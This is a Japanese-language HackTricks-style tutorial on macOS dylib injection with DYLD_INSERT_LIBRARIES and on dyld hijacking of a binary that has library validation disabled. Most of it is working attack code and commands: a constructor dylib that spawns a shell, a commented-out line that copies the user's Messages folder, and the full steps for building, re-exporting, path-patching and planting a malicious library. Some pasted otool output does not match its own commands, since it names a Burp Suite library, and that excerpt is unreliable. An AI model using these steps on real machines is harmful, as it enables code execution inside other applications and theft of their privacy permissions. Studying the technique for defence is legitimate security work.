# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>macOS DyldハイジャックとDYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>DYLD_INSERT_LIBRARIESの基本例

シェルを実行するために**インジェクトするライブラリ** :

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

攻撃対象のバイナリ:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-example"></span>Dyldハイジャックの例

標的となる脆弱なバイナリは`/Applications/VulnDyld.app/Contents/Resources/lib/binary`です。

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

先ほどの情報から、**読み込まれたライブラリの署名を検証しておらず**、次の場所からライブラリを**読み込もうとしている**ことがわかります:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

ただし、最初のものは存在しません:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

そのため、これを乗っ取ることができます! 正規のライブラリを再エクスポートすることで、**任意のコードを実行し、同じ機能をエクスポートする**ライブラリを作成します。また、想定されるバージョンでコンパイルすることを忘れないでください:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

コンパイルします:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

ライブラリ内に作成された再エクスポート先のパスはローダーからの相対パスです。エクスポートするライブラリの絶対パスに変更しましょう:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

最後に、これを**乗っ取った場所**にコピーします:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

そしてバイナリを**実行**し、**ライブラリが読み込まれた**ことを確認します:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Telegramのカメラ権限を悪用するためにこの脆弱性を利用する方法についての優れた解説は[https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup>にあります。

## <span class="translation-source-anchor" id="bigger-scale"></span>大規模な利用

予期しないバイナリへのライブラリのインジェクトを試す場合は、イベントメッセージを確認して、プロセス内でライブラリが読み込まれたタイミングを特定できます（この場合はprintfと`/bin/bash`の実行を削除してください）。

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [CVE-2023-26818 - macOSでTelegramを利用してTCCを回避](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
